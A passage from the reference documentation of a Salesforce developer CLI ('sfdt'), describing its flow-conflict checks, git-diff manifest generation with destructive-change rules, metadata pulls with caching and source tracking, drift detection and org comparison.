Test results are read with no row limit, newest first. A result is matched to its flow by definition id, and by name only when an id is missing. If the Salesforce CLI stops at its own record cap (`org-max-query-limit`, 50,000 rows by default), the cut-off is reported in `errors` and every tested flow with a test that has no row in what was read shows `results` as unknown; raise `org-max-query-limit` or `SF_ORG_MAX_QUERY_LIMIT` to read them all. Coverage counts the distinct elements any test covered (`FlowElementTestCoverage`); when those rows cannot be read it falls back to the best single test (`FlowTestCoverage`). In the org this was checked on, coverage rows were written only when a test run asked for coverage (seen in the check, not in its saved captures), so a tested flow can have none. The version each result ran on comes from `FlowTestResult.FlowVersionNumber`; if the org refuses that field the results are read without it, their version is `unknown` and `errors` says why. The version behind coverage rows that point at no active version is read from the Tooling `Flow` object (`SELECT Id, DefinitionId, VersionNumber FROM Flow WHERE Id IN (…)`). The command never runs tests and never writes to the org.

**`sfdt flow conflicts`.** Groups the active record-triggered flows that fire on the same object, timing and event, lists each group in trigger order, and flags only the groups where that order is not fully set or not fully known. The rule comes from Salesforce Help, [Define the Run Order of Record-Triggered Flows for an Object](https://help.salesforce.com/s/articleView?id=sf.flow_task_trigger_run_order.htm&language=en_US&type=5):

- "Flows with the same trigger (before- or after-save) on the same object with trigger order values from 1 to 1,000 run in ascending order", "Flows without trigger order values run next and in the order of their activation dates", and "Flows with trigger order values from 1,001 to 2,000 run next and in ascending order".
- "Multiple flows with the same trigger order value run in alphabetical order based on the flows' API names."
- "You can define a trigger order value only for before-save or after-save flows on an object." An after-save flow cannot run "before a before-save flow or an Apex trigger, even if the trigger order value is lower".
- "Ordering record-triggered flows has no direct effect on any associated scheduled or asynchronous paths."

A group is not flagged (`flagged: false`) when every flow in it has a trigger order value of its own and is known to have an immediate path. Otherwise each flow that keeps it from being ordered has an `orderIssue`: `unset`, `duplicate` (another flow has the same value), `unreadable` (counts as unordered), `noImmediatePath` (only scheduled or asynchronous paths), `pathsUnread` (an after-save flow whose definition was not read, so it may have only such paths; check it in Salesforce's Flow Trigger Explorer) or `unsupported` (a before-delete flow). Flows are named by their full API name, with the namespace (`flowId`, `apiName`).

`totalGroups` counts every overlap and `flaggedGroups` the flagged ones. A flow whose definition the org does not return, such as one from a managed package, is listed in `errors` and placed from its `FlowDefinitionView` row (one extra query, only when needed). That row has the trigger order but not the entry criteria (`entryCriteriaRead: false`) or the paths. An after-save flow may have only scheduled or asynchronous paths, so a group with an unread one is always flagged (`scheduledPaths: null`). A before-save flow cannot have such paths ([Salesforce Trailhead](https://trailhead.salesforce.com/content/learn/modules/record-triggered-flows/add-a-scheduled-task-to-your-flow): "You can use scheduled paths only when the flow uses the Actions and Related Records option"), so an unread one counts like any other (`scheduledPaths: 0`). Flows are grouped by the API name of their object, never by its label, which two objects can share. A flow whose row does not give the object's API name or the event is named in `unplacedFlows` when it may share a trigger with another flow, because a group may be missing it.

Code Analyzer rules with no sfdt counterpart: `CyclicSubflow` (see the subflow graph in the GUI), `DefaultCopy`, `SameRecordUpdate`, `PreventPassingUserDataIntoElementWithSharing` and `PreventPassingUserDataIntoElementWithoutSharing`. One difference remains where the names match: sfdt checks one flow at a time, so `TRIGGER_SYNC_CALLOUT` and `TRIGGER_WAIT_EVENT` do not follow subflows the way Code Analyzer's rules do. Like Code Analyzer, sfdt applies both to every flow with a trigger type. Each finding's title names a record-, schedule- or platform event-triggered flow; any other trigger type is called "a triggered flow". An org can refuse such a flow. The records captured from an org show an active schedule-triggered flow with a wait element, and an after-save record-triggered flow with a callout on its immediate path stored as an invalid draft. Seen in the same org check, but not in the saved captures: the org would not save a wait element in an after-save record-triggered flow or in a platform event-triggered flow (as Active or as Draft), and would not activate that callout flow. No other trigger type was tried with a wait, and only an after-save flow was tried with a callout. `flow scan` reads active versions, so it does not report on drafts. The browser extension reads the version whose id it is given (from Flow Builder's URL), or the newest saved version when it is given a definition id or an API name (an input of exactly 15 or 18 letters and digits is treated as an id and never looked up as an API name); it does not filter on status, so it can read a draft.

---

## Commands: Metadata and Source Control

### sfdt manifest

Generates a `package.xml` from a git diff. Changed files are resolved to metadata types and member names through the Salesforce metadata registry (the `@salesforce/source-deploy-retrieve` library the Salesforce CLI itself uses), so every type the CLI deploys is covered and members are named the way `package.xml` expects. Optionally invokes AI to check the manifest for likely missing dependencies before you deploy.

```bash
sfdt manifest                                    # diff main...HEAD → manifest/release/preview-package.xml
sfdt manifest --base develop                     # diff from develop
sfdt manifest --base abc1234                     # diff from a specific commit SHA
sfdt manifest --name 1.2.0                       # named release → rl-1.2.0-package.xml
sfdt manifest --name sprint-q2                   # free-form name → rl-sprint-q2-package.xml
sfdt manifest --name today                       # date stamp → rl-2026-05-06-package.xml
sfdt manifest --package feature-a               # scope diff to one package directory
sfdt manifest --package feature-a --name 1.2.0  # scoped + named → rl-1.2.0-feature-a-package.xml
sfdt manifest --package all --name 1.2.0        # all packages → rl-1.2.0-package.xml
sfdt manifest --output deploy/pkg.xml            # custom output path
sfdt manifest --destructive dist/del.xml         # also write destructiveChanges.xml
sfdt manifest --print                            # print to stdout instead of writing a file
sfdt manifest --ai-cleanup                       # run AI dependency check on the manifest
sfdt manifest --no-ai-cleanup                    # skip AI check even when AI is enabled
```

**Options:**

| Option | Description |
|---|---|
| `--base <ref>` | Base git ref to diff from (default: `main`). Accepts branch names or commit SHAs. |
| `--head <ref>` | Head git ref to diff to (default: `HEAD`) |
| `--name <label>` | Release label for the output filename: semver (`1.2.0`), free-form (`sprint-q2`), or `today` (resolves to `YYYY-MM-DD`). Omit for a preview manifest. |
| `--version <label>` | Alias for `--name` (backward compatibility) |
| `--package <name\|all>` | Scope the git diff to a specific package directory (matched by the last path segment, e.g. `feature-a` for `force-app/feature-a`). Use `all` (the default) to span all package directories. |
| `--output <path>` | Output path for `package.xml`. Overrides the computed path. |
| `--destructive <path>` | Also write a `destructiveChanges.xml` for deleted components to this path |
| `--ai-cleanup` | Run AI dependency analysis on the generated manifest. At a terminal it runs without the flag when `features.ai` is on. Without a terminal (CI, a pipe, the MCP server) or with `SFDT_NON_INTERACTIVE=true` it runs only with this flag, asks the AI once and prints the answer; no interactive session is started. |
| `--no-ai-cleanup` | Skip AI dependency analysis even when `features.ai` is enabled |
| `--print` | Print `package.xml` to stdout instead of writing a file |
| `--json` | Print one JSON envelope on stdout: `result` holds `base`, `head`, `package`, `manifest` and `destructiveManifest` (the files written, or `null`), `additive` and `destructive` (members per metadata type), `ignored` (changed files `.forceignore` excludes) and `notDeleted` (removed components that are not in `destructive`, each with `type`, `member`, `code`, `reason` and `path`; see "Deletions that are held back" below). A changed file with no metadata type is an error envelope that lists the files, and nothing is written. With `--print` the XML is in `packageXml`; with `--ai-cleanup` the answer is in `aiAnswer` |

**API version:** the `<version>` in the generated `package.xml` is the project's `sourceApiVersion` (from `sfdx-project.json` or `.sfdt/config.json`). Without one, sfdt uses the newest version in its API-version registry that is generally available today (68.0 for Winter '27). Every surface that needs a version and finds none in the project uses the same default: `sfdt compare --output`, `sfdt deploy --smart` and the deployment assistant, `sfdt release` manifests, `sfdt soql plan`, `sfdt record`, `sfdt events`, the dashboard's manifest builder and the bridge's `manifest.render`. `sfdt events tail` prefers the version the org reports.

**Output filename convention:**

| Scenario | Output path |
|---|---|
| No `--name` | `manifest/release/preview-package.xml` |
| `--name 1.2.0` (all packages) | `manifest/release/rl-1.2.0-package.xml` |
| `--name 1.2.0 --package feature-a` | `manifest/release/rl-1.2.0-feature-a-package.xml` |
| With `manifestLayout: subpath` | `manifest/release/feature-a/rl-1.2.0-package.xml` |

**Merge-base resolution:** When `--base` is a branch name, sfdt automatically computes the merge-base between the base branch and HEAD. This prevents including commits already on the base branch in your manifest. To bypass this and diff from the branch tip directly, pass an explicit commit SHA.

**Multi-package projects:** If your `sfdx-project.json` has multiple `packageDirectories`, use `--package <name>` to scope the diff to one directory. The package name is the last segment of the directory path (e.g. `force-app/feature-a` → `feature-a`). Set `manifestLayout: subpath` in `.sfdt/config.json` to organize outputs into per-package subdirectories.

**Which folders are compared:** the package directories of `sfdx-project.json`, every one of them, each as a whole folder. A change in a package directory that is not the default one is in the manifest like any other. A folder is matched from the start of the path and as a whole: `pkg` is not `pkg2`, `x/force-app` is not `force-app`, and with the package directories `packages/a` and `packages/b` a change under `packages/other` is not compared. A changed file outside every package directory is out of scope: no manifest lists it and nothing is said about it, because a deploy from a manifest reads the package directories only. Every changed file inside one is in the manifest, counted as excluded by `.forceignore`, or stops the command by name (see "Files with no metadata type"); only dotfiles and files under `__tests__/` are left out without a word. Paths are read as `sfdx-project.json` may write them (`pkg2/`, `./pkg2`, `packages\b`), `.` is the whole project, and a project in a subdirectory of its git repository sees only its own folders. A package directory outside the project folder (`../shared`) is left out of the comparison: the command goes on with the others and warns once, naming it (with `--json`, in `warnings`). Changes there are not compared, and a component it holds is not deleted: a class or a label removed from a package directory inside the project and still in that directory, or moved there, is named with the reason and stays out of the destructive manifest. That directory has to be in the same git repository. When git cannot list it at the head ref (it lies outside the repository) or lists no file in it, no deletion is decided at all: every removed component of that run is named with that reason (`source-unlisted`) and none is deleted, while additions and changes go on as usual. Commit the directory to the repository, or take it out of `sfdx-project.json`, to get deletions back. The disk is asked too: a removed component that is still in a package directory on disk, in files git ignores, files not committed yet, or behind a symlink or submodule, is not deleted, and only that component is held back. A symlink that leads nowhere (unless git ignores it), a symlink to a folder that git wrote as a text file (`core.symlinks=false`, usual on Windows), a submodule that is not checked out at the commit the project has (run `git submodule update --init --recursive`), and folders that link to each other over and over hold back every deletion of that run, because what they hold is not known. A link that is itself named like a dotfile or `node_modules` does not count; a link into a `node_modules` that is not installed yet does. When no package directory is inside the project, the command stops and says so. A project that names no package directory (`packageDirectories: []`) is compared under the top folder of `defaultSourcePath`. A changed file with no metadata type stops the command in every package directory, as in the default one. A deletion is judged more widely than a change: a removed component that is still in the source anywhere under the first folder of a package directory (`packages/other` beside `packages/a`, `force-app/other` beside `force-app/main/default`) is not deleted and is named with the reason, also when it was moved there, and it is not deployed from there. A copy in a top folder that holds no package directory (`unpackaged/`) does not keep a deletion back. `--package <name>` narrows what is compared, not what protects: a component removed from the named package and still in another package directory (also when that is `.`, the whole project, or outside the project) or in a folder beside one is not deleted, so `--package` can hold back more deletions than it did. When a label was removed, a labels file in those folders that cannot be read stops the command, because the label may still be in it; `sfdt release` stops the same way on such a file beside a package directory, and it holds back deletions for a package directory outside the project as described above. The same holds for `sfdt deploy --smart`, `sfdt pr-description`, the component list of `sfdt review` and the dashboard's "Build manifest from git diff".

**AI dependency cleanup:** The AI reviews the manifest against the actual source files and flags likely missing dependencies (e.g. a new `CustomField` that's missing its parent `CustomObject`, or an `ApexClass` referenced in a `Flow` that's not included). It groups findings into MISSING, RISKY, and OK and concludes with a one-line verdict.

**Destructive changes:** If the diff removes components, sfdt warns you. Rerun with `--destructive <path>` to emit the `destructiveChanges.xml` alongside the additive manifest. A component is listed for deletion only when nothing at the head ref can be that component, in any package directory of `sfdx-project.json` or under the first folder of one:

- a git rename that gives a component a new name deletes the old member and adds the new one (it only deletes the old one when `.forceignore` names the new file);
- a rename that changes only the case of a name (`Billing.cls` → `billing.cls`), its URL-encoding (`(` ↔ `%28`) or its Unicode form deletes nothing: Metadata API names do not depend on case, so the old and the new name are one component in the org;
- deleting one deployed file of a bundle (an LWC, an Aura component, a static resource folder) that still exists redeploys the bundle, it does not delete it. When the deletions leave the folder of an LWC or an Aura component with only files that are never deployed (anything under its `__tests__/`, dotfiles, files `.forceignore` names), the bundle no longer exists and is deleted; with any other file left in the folder it is redeployed. A static resource folder is treated the same way only when the `.resource-meta.xml` beside it is deleted too: while that file is left, the static resource is listed as changed, not deleted;
- a component moved to another package directory, or to another folder of the same one, is not deleted, also when `--package` scopes the diff to the directory it left. In a folder of its type (`lwc/`, `aura/`, `staticresources/`, `objects/`, …) it keeps its name and is deployed from there; so does an object one folder deeper (`objects/billing/Parcel__c`). Anywhere else a file that ends with the path of one of its removed files (`card/card.js`) is enough to keep it: in a folder that is not of its type, and for a bundle one folder deeper in its type folder (`lwc/archive/card`, which the Salesforce library reads as a bundle named `archive`);
- a component moved, in the same way, to a directory that `.forceignore` names is not deleted either: neither manifest lists it, and the org keeps it. The same holds when an ignored copy of a deleted component stays in another folder. To remove such a component from the org, delete it there yourself;
- an object whose own file is gone while fields of it remain, and a report, dashboard, document or email folder that still holds a member, are not deleted.

**Deletions that are held back:** the last step before a component is listed for deletion asks the Salesforce library (`@salesforce/source-deploy-retrieve`, the one the Salesforce CLI deploys with) what the head ref holds. Every package directory is read three ways: as whole directories the way a deploy reads them, the same with the files `.forceignore` names, and file by file. The component is not deleted when one of these holds:

- the library finds a component of that type and name, a child of it, or a member of the folder it is. Names are compared as an org compares them: without regard to case, URL-encoding or Unicode form, and without the `namespace` prefix of `sfdx-project.json` (`ns__Parcel__c` and `Parcel__c` are one component);
- a file at the head ref ends with the path of one of the component's removed files (`card/card.js`, `Account/fields/Tier__c.field-meta.xml`, `Billing.cls`), and the library reads that file under another name or cannot place it: the component may only have moved, and its name cannot be decided. A file the library reads as a component of another type (`staticresources/card/card.js` for the LWC `card`) does not count;
- the library cannot tell which children a parent has (an object or a bot kept outside `objects/` or `bots/`): no field, list view or version of a parent of that name is deleted;
- the library cannot read the source at the head ref at all: nothing is deleted.

The one exception is the bundle rule above: files left in an LWC, Aura or static resource folder that the change removed every deployable file from do not keep the bundle of that folder, so a Jest test left behind does not keep its bundle. They do keep any other component they belong to.

Each component held back is printed in one line with its reason, after the count, and nothing is dropped in silence:

```
2 removed component(s) not listed as deleted, because the source may still hold them:
  - ApexClass:Billing: still in the source at pkg2/main/default/classes/Billing.cls, which is not deployed (.forceignore or __tests__)
  - LightningComponentBundle:card: its name cannot be decided: force-app/main/default/lwc/archive/card/card.js has the path of the removed force-app/main/default/lwc/card/card.js, and the Salesforce library reads it as LightningComponentBundle:archive
```

With `--json` the same list is `result.notDeleted`. Its `code` is `in-source` (the library finds it at `path`, or it is a label still in a labels file), `in-source-not-deployed` (found, but only in files that are never deployed), `child-in-source`, `folder-in-use`, `deployed-as` (this change deploys it under another spelling of its name, for example after a rename by case), `name-undecided`, `head-unreadable`, `source-unlisted` (the files of a package directory, a symlink or a submodule could not be listed, so no deletion of the run was decided) or `members-unknown` (a whole `CustomLabels` file whose removed labels are not known; such a file is never listed as deleted); `path` is the file that keeps it, the removed file for `members-unknown`, or `null`. If a component in that list is really gone, delete what is left of it in the source (the file named in the reason), or delete it in the org yourself. `sfdt deploy --smart`, `sfdt release` (also in the release README), the dashboard's "Build manifest from git diff", the VS Code smart deploy summary and the prompt of `sfdt pr-description` report the same list.

**File names:** paths are read from git exactly (NUL-separated), so a name with accents, spaces, quotes, backslashes or tabs gives the member name the file has. A project in a subdirectory of the repository reads its own tree. If git cannot list the files of a ref, or reports a changed file that the ref's file list does not hold, `sfdt manifest` fails and writes nothing: it never guesses whether a component is gone.

**Members kept inside one file:** a changed `CustomLabels` file contributes the individual `CustomLabel` members that were added or changed, and a label removed from the file goes to the destructive list, unless a label of that name (whatever its case) is still in that file or in another `CustomLabels` file at the head ref. A labels file that cannot be read in full (merge markers, an entry without a name) is deployed as a whole and deletes nothing; if such a file was deleted, the command fails, because which labels to delete is not known. A labels file `.forceignore` names is not deployed, so as a changed file it is not read and stops nothing: a labels file renamed to a path that `.forceignore` names, or to a name that is no labels file, counts as deleted (its labels are deleted one by one, or the command fails when they cannot be read), and one renamed the other way counts as added. At the head ref an ignored labels file still keeps the labels it holds from being deleted, like any other file there.

**Files with no metadata type:** if a changed file under a package directory cannot be resolved to a metadata type, `sfdt manifest` prints the files, writes nothing and exits with code 1. A manifest that leaves a changed file out would deploy without it. If the file is not metadata (a note, a script, tooling config), add it to `.forceignore`: ignored files are left out and counted in the output. Dotfiles and anything under `__tests__/` are always left out. The same rule applies to `sfdt deploy --smart`, `sfdt retrofit`, `sfdt release` and the dashboard's "Build manifest from git diff".

**Types a manifest cannot list:** the Salesforce metadata registry keeps four Data Cloud types out of every `package.xml` (`DataspaceMember`, `DataModelObjectMapping`, `DataModelObjectRelationship` and `SecondaryIndex`, the `.json` files of a `d360` folder). The Salesforce CLI sends them only in a deploy from source (`sf project deploy start --source-dir`). When such a file changed, `sfdt manifest` names the files and their type, writes nothing and exits with code 1, as do `sfdt deploy --smart`, `sfdt retrofit`, `sfdt release` and the dashboard (HTTP 422, the files under `unlistable`): a manifest built without them would deploy a release that leaves them out. `.forceignore` is not the answer here, because it would keep the files out of every deploy.

---

### sfdt pull

Pulls what changed in the configured default org into your local source directory. The output says in its first line which of two ways the pull went.

**An org with source tracking** (a scratch org, or a sandbox with tracking turned on) is pulled with its own tracking. sfdt lists no inventory and does not read the cache. It first asks `sf project retrieve preview --target-org <org>` what changed in the org since this project last retrieved from or deployed to it, and stops before it retrieves anything, with exit code 1, in three cases:

- A component changed both in the org and in the local source. The pull names each such component with its files and says how to go on. In a project that never retrieved from or deployed to the org, every component that both sides hold is such a conflict.
- A file of a component that the pull would overwrite or delete holds uncommitted changes. The pull names the files: commit or stash them and pull again. The Salesforce CLI (2.161.16) reports no conflict for a component that was deleted in the org, also when its local file was changed, and deletes the file.
- The pull would delete a file that the git repository of the project holds no copy of: git ignores it, it is in a submodule or outside the repository, or there is no repository. The pull names the files and says how to go on. A pull that only overwrites such a file does not stop, so keep a copy of work in ignored files.

Otherwise it runs one `sf project retrieve start --target-org <org>` without a selection and without `--ignore-conflicts`, which brings the changes and deletes the local files of a component that was deleted in the org, and lists what it did. `--dry-run` shows the answer of the preview: the changes, the deletions and the conflicts. For an org that sf records as tracking, `--status` says that a pull uses its source tracking, and the cache only with `--full`.

**The cache** is used for an org without source tracking (production, most Developer Edition orgs), with `--full`, and in a project that sets `pullConfig.metadataTypes`, since the tracking of the org cannot be limited to those types. sfdt takes the answer from `tracksSource` in `sf org list`; when sf has no record for the org, the preview is tried and the name of its error decides. Only components that have changed in the org since the last pull are re-fetched, making subsequent pulls significantly faster. The Salesforce CLI reports no conflict on an org without source tracking, so before it retrieves, `sfdt pull` asks git whether a file of a component it is about to retrieve holds uncommitted changes. If one does, it names the files, retrieves nothing and exits 1: commit or stash them and pull again. Git cannot tell for a file that it ignores, for one in a submodule or outside the project's repository, and in a folder that is not a git repository: the pull overwrites such a file without a warning, so keep a copy of work in ignored files. The dashboard's delta pull chooses between the two ways by the same rule and stops for the same reasons. **Cancel** on its Pull page keeps a delta pull from starting its retrieve. A retrieve that has already started is ended only for an org without source tracking; otherwise it runs to its end, because ending the Salesforce CLI while it records the tracking can make it say that the org has no changes. A pull that retrieves in several batches starts no further batch.

After a pull with the cache, the cache records the components that were retrieved and keeps every other cached row; a row is removed only when the org's fresh listing no longer contains that component (for the metadata types that listing covers). So a pull after an incremental pull fetches only what changed since.

```bash
sfdt pull             # what changed in the org
sfdt pull --full      # everything the org lists, with the cache, and rebuild the cache
sfdt pull --status    # show cache status (last pull time, component counts)
sfdt pull --dry-run   # show what would be retrieved without retrieving
sfdt pull --metadata ApexClass:MyClass --org uat   # only this metadata, from this org
sfdt pull --agent My_Agent --org uat               # an agent with its versions
```

`--metadata <Type[:Name]>` (repeatable) or `--manifest <file>` retrieves exactly that metadata with one `sf project retrieve start`, from the default org or the one named with `--org`. It overwrites the local files, and neither reads nor updates the cache. With one of them, `--json` returns the files that were written; a component the org could not give makes it an error, although `sf` itself exits 0.

`--agent <Name>` retrieves an agent in the same way: its `AiAgentDefinition`, its versions (`AiAgentDefinitionVersion:<Name>#*`) and their committed bundles (`AiAuthoringBundle:<Name>_[0-9]*`: every bundle whose name starts with `<Name>_` and a digit), with `--root-type-with-dependencies AiAgentDefinitionVersion`, so that `sf` also brings what the versions depend on. `--agent <Name>#<version>` asks for that one version and the bundle `<Name>_<version>`. It cannot be combined with `--metadata`, `--manifest`, `--dry-run`, `--full` or `--status`.

Run in a terminal without flags, `sfdt pull` offers a menu. **Preview changes only** runs `sf project retrieve preview --target-org <org>`, which reads source tracking (it has no `--source-dir` flag). **Retrieve the package directories (no cache)** runs `sf project retrieve start --source-dir <each package directory> --target-org <org>`; it was called "Pull with verbose output" and passed a `--verbose` flag that `sf project retrieve start` does not have.

**Configuration (`pull-config.json`):**

```json
{
  "metadataTypes": [
    "ApexClass",
    "ApexTrigger",
    "LightningComponentBundle",
    "CustomObject",
    "CustomField",
    "Layout",
    "FlexiPage",
    "PermissionSet",
    "Flow"
  ],
  "targetDir": "force-app/main/default"
}
```

Cache behavior is controlled via `pullCache` in `.sfdt/config.json` (set during `sfdt init`):

```json
{
  "pullCache": {
    "enabled": true,
    "parallelism": 5,
    "batchSize": 100
  }
}
```

Add or remove metadata types to control what gets pulled. Run `sfdt pull` after changes are made directly in the org (e.g. by an admin) to bring your source directory in sync. Use `--full` to reset the cache and force a complete re-retrieve.

**What the pull lists:** the component list holds the metadata types the org lists, or those of `metadataTypes`, as they are named: no child type is added to a parent, since the parent's retrieve already brings them. Reports, dashboards, documents and email templates are listed folder by folder and so are pulled too; a folder itself is not listed. When a type or a folder could not be listed, the pull says `The pull is incomplete:` with their names, pulls the rest, and with nothing left to pull says `Nothing to pull in what could be listed` instead of calling the org up to date.

**Which org:** `sfdt pull` reads `defaultOrg` of `.sfdt/config.json`. The component list and every retrieve name that org (`--target-org`); the Salesforce CLI's own default org (`sf config get target-org`, `SF_TARGET_ORG`) is not used, even when it is a different org.

**A batch that fails:** a pull with the cache (also with `--full`) retrieves the components in batches (`pullCache.batchSize`, default 100), each as its own `sf project retrieve start`. When the org has no source tracking, up to `pullCache.parallelism` (default 5) of them run side by side. Against a source-tracked org (a scratch org, or a sandbox with source tracking), or when `sfdt` cannot tell, they run one at a time: those processes share the Salesforce CLI's local source-tracking store, and side by side they can damage it (`isomorphic-git error: Invalid checksum in GitIndex buffer` or `Index file is empty`, seen with Salesforce CLI 2.161.16). Every later retrieve then fails, also a plain `sf project retrieve start`. To repair a damaged store, note the local changes you have not deployed yet, delete the folder `.sf/orgs/<id of the org>/localSourceTracking` in the project and run `sf project reset tracking --no-prompt --target-org <org>`; the Salesforce CLI then takes the project and the org to be in sync. `sf project delete tracking` does not repair it. For the same reason, do not run two pulls or retrofits in one project at the same time, and after cancelling one wait until its `sf` process has ended. A batch the Salesforce CLI ended with an error is run again after the other batches have finished, one batch at a time: once as it is, unless the error names a metadata type the Salesforce CLI does not know (next paragraph). If it works then, its components count like any others. If it fails again, it is listed once under `N batch(es) had errors`, starting `Retried once on its own and failed again:`. A batch that timed out, was cancelled or could not be started is not run again. When a batch failed, `sfdt pull` ends with exit code 1; what was retrieved stays in the project and in the cache, so the next `sfdt pull` asks for the rest. Components left out only because the Salesforce CLI does not know their type do not make it fail. `sfdt retrofit` and the dashboard's delta pull retrieve in the same way, `sfdt monitor backup` always side by side, and all run a failed batch again in the same way (a dashboard pull that has been cancelled runs no batch again; the batches of a backup do not share a source-tracking store), and each gives the reasons: `sfdt retrofit` prints `N batch(es) had errors:` and the first ten reasons (all of them in `retrieveErrors` with `--json`), the dashboard lists the first 20 in the log of the pull (followed by `… +N more` when there are more), and a backup has the first 20 of them as findings. When the project's source has local changes that conflict with changes in a source-tracked org, a batch of `sfdt pull` that names such a component can still fail, also with `--full` and also when it is run again: of these four, only a backup is not affected by such a conflict, because it does not retrieve in the project (see **Backup** under `sfdt monitor`).

**Components that share one file:** some components normally have no file of their own in the project. Every `CustomLabel` is then in `CustomLabels.labels-meta.xml`, and single workflow alerts and rules, sharing rules, matching rules and assignment, auto-response and escalation rules are in the file of their object. A project can change that with `sourceBehaviorOptions` in `sfdx-project.json`: with `decomposeCustomLabelsBeta2` or `decomposeWorkflowBeta`, for example, custom labels or the single parts of a workflow have files of their own. When two batches each retrieve some of the components of one shared file, the file written last can replace the other. `sfdt` therefore puts all the components it retrieves that normally belong in one such file into the same batch, whatever `sourceBehaviorOptions` says, and also when there are more than `pullCache.batchSize`. Such a larger batch names its components in a temporary `package.xml` (`--manifest`) instead of one `--metadata` per component. When `sfdt` writes into the project (`sfdt pull`, `sfdt retrofit`, the dashboard's delta pull), it asks for the whole file (for example `Workflow:Account`) even if only one alert in it changed, because the Salesforce CLI would otherwise rewrite the file with only that alert. This also holds for `--metadata` and pull groups, but not for `--manifest`: list the parent in the manifest yourself. Custom labels are the exception: the Salesforce CLI adds them to the labels already in the file. The Salesforce CLI can overwrite local edits of a shared file without reporting a conflict, so commit them before a pull. The one-batch rule holds for `sfdt pull`, `sfdt retrofit` (whose default types include `CustomLabel`), the dashboard's delta pull and `sfdt monitor backup`.

**A metadata type the Salesforce CLI does not know:** an org can list components of a type that the Salesforce CLI's metadata registry does not have (seen with Salesforce CLI 2.161.16: `ContentWorkspacePermission`). The Salesforce CLI then fails the whole batch with `Missing metadata type definition in registry for id '<type>'`, the other components of the batch included. Such a batch is retrieved again without the components of that type, for up to three such types in one batch; a batch that holds nothing else is not retrieved again. The components left out are listed as an error that starts `Not retrievable with the Salesforce CLI:`, and what the new retrieve returns for the rest of the batch counts like any other batch. `sfdt retrofit`, the dashboard's delta pull and `sfdt monitor backup` do the same; in a backup those components are not backed up, and the error is one of the backup's reasons (see **Backup** under `sfdt monitor`).

---

### sfdt drift

Detects metadata drift between your local source files and a target org. Drift occurs when changes are made directly in the org without being committed to source control. The result is written to `logs/drift-latest.json` and appears in the web dashboard.

```bash
sfdt drift
sfdt drift --org staging
sfdt drift --direction deploy       # what a deploy of the local source would change
sfdt drift --fail-on-drift          # exit 1 when a component differs
```

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org alias to check for drift (defaults to `config.defaultOrg`) |
| `--direction <pull\|deploy>` | `pull` (default): what a retrieve from the org would change in the local source. `deploy`: what a deploy of the local source would change in the org |
| `--fail-on-drift` | Exit 1 when the status is `drift`. Without it the exit code says only whether the check ran |
| `--json` | One JSON envelope on stdout: `driftStatus`, `direction`, `comparedBy`, `notCompared` and `components` |

Use drift detection as a pre-deployment sanity check to ensure no one has been making changes directly in the org that would be overwritten by your deployment.

**The status** is `clean`, `drift` or `incomplete`. `clean` means that everything was compared and nothing differs. `incomplete` means that nothing that was compared differs, but one or more components were not compared: they are listed with the state **Not compared** and the reason, and `notCompared` counts them. `--fail-on-drift` fails on `drift` only; on `incomplete` it exits 0 and prints a warning. The dashboard (Drift page, dashboard card, Logs), the VS Code Org Health tree, the bridge `drift` kind (Chrome Drift Check tool) and the MCP tool `sfdt_drift` show `incomplete` as its own state, never as clean or in sync.

**`--direction deploy`** reads `sf project deploy preview --json`: `toDeploy` is **Modified** (new or changed in the local source: the preview does not tell the two apart), `toDelete` is **Deleted** (deleted from the local source, still in the org), and `conflicts` are listed as conflicts.

**An org without source tracking** (production, most Developer Edition orgs, a sandbox with tracking turned off). The Salesforce CLI cannot say what changed there, so `sfdt drift` says that the org has no source tracking, retrieves everything the package directories of the project hold into a temporary project, never into yours, and compares the files (the same comparison as `sfdt compare --content`). A component whose files are in more than one package directory is **Not compared**. sfdt takes the answer from `tracksSource` in `sf org list`; when sf has no record for the org, the preview runs and its error `NonSourceTrackedOrgError` decides. Any other error of the preview stays an error.

- **Modified**: both sides hold the component and the files differ. A file that was written by hand and deployed, and never retrieved since, also differs, because the org adds default values to it. Retrieve such a component once.
- **Deleted** (with `--direction deploy`: **Added**): the local source holds it and the org does not. This is said only for a type whose listing in the org is complete; otherwise the component is **Not compared**.
- **Added** (with `--direction deploy`: **Deleted**): only the org has it. This is reported for the types the local source uses, and only where the org lists nothing but components made by its users (classes, triggers, pages, flows, custom objects and fields and the like). A report, dashboard, document or email template is reported when its folder is in the local source. Standard and managed-package components are left out. Layouts, list views and other types in which the org lists its own components unmarked are not reported; `sfdt compare` lists everything the org holds.
- **Not compared**: profiles and permission sets (a retrieve returns only a part of them), folders, a component the retrieve did not return, and a type the org could not list (shown under the name `*`). A component kept inside the file of its parent, such as a custom label, is covered by the comparison of that file.

**An org with source tracking** (scratch orgs and sandboxes with tracking turned on). The check runs `sf project retrieve preview --json` and reads the result's `toRetrieve` (changed in the org: **Modified** when a local file backs the component, **Added** when it does not), `toDelete` (**Deleted**: gone from the org, still in local source) and `conflicts` (changed on both sides: listed as conflicts, recorded as **Modified**). Components matched by `.forceignore` are counted and shown but are not drift. Only the JSON on stdout is read; what `sf` prints on stderr (such as an update notice) is shown when the preview fails. The command fails instead of reporting the org as clean when the preview cannot be read: `sf` exits non-zero or returns a non-zero `status`, `toRetrieve`, `toDelete` or `conflicts` is not an array, or a listed component has no `fullName`. A drift run started from the dashboard that fails is recorded in `logs/drift-latest.json` with status `error` ("drift is unknown"), never as clean; the Drift page, the dashboard card and the bridge `drift` kind (Chrome Drift Check tool) show that status.

**See also:** [Drift vs Compare](#drift-vs-compare-choosing-the-right-tool)

---

### sfdt compare

Compares the full metadata inventory between two orgs, or between local source and an org. Unlike `sfdt drift` (which checks for modified metadata within a component), `sfdt compare` checks for the presence or absence of entire metadata members across both sides.

The local inventory is read through the Salesforce metadata registry, so it holds every type and names members the way the org does (`Folder/Report`, `Object.Field`, individual custom labels). Files excluded by `.forceignore` are not part of it.

```bash
sfdt compare                                  # local source vs default org
sfdt compare --target sandbox-uat            # local source vs a named sandbox
sfdt compare --source prod --target sandbox  # org-to-org comparison
sfdt compare --output deploy/missing.xml     # write source-only items as package.xml
sfdt compare --content                       # also compare the content of what both sides hold
```

**Options:**

| Option | Description |
|---|---|
| `--source <alias\|local>` | Source side of the comparison. Use `local` for your checked-out source, or an org alias (default: `local`) |
| `--target <alias>` | Target org alias to compare against (defaults to `config.defaultOrg`) |
| `--output <file>` | Write a `package.xml` containing only the source-only items (items in source but not in target) to this file |
| `--content` | Also retrieve the components both sides hold and compare their files |

**How it works:**

1. Fetches metadata inventory from the source (local glob or `sf org list metadata`) and target (`sf org list metadata`).
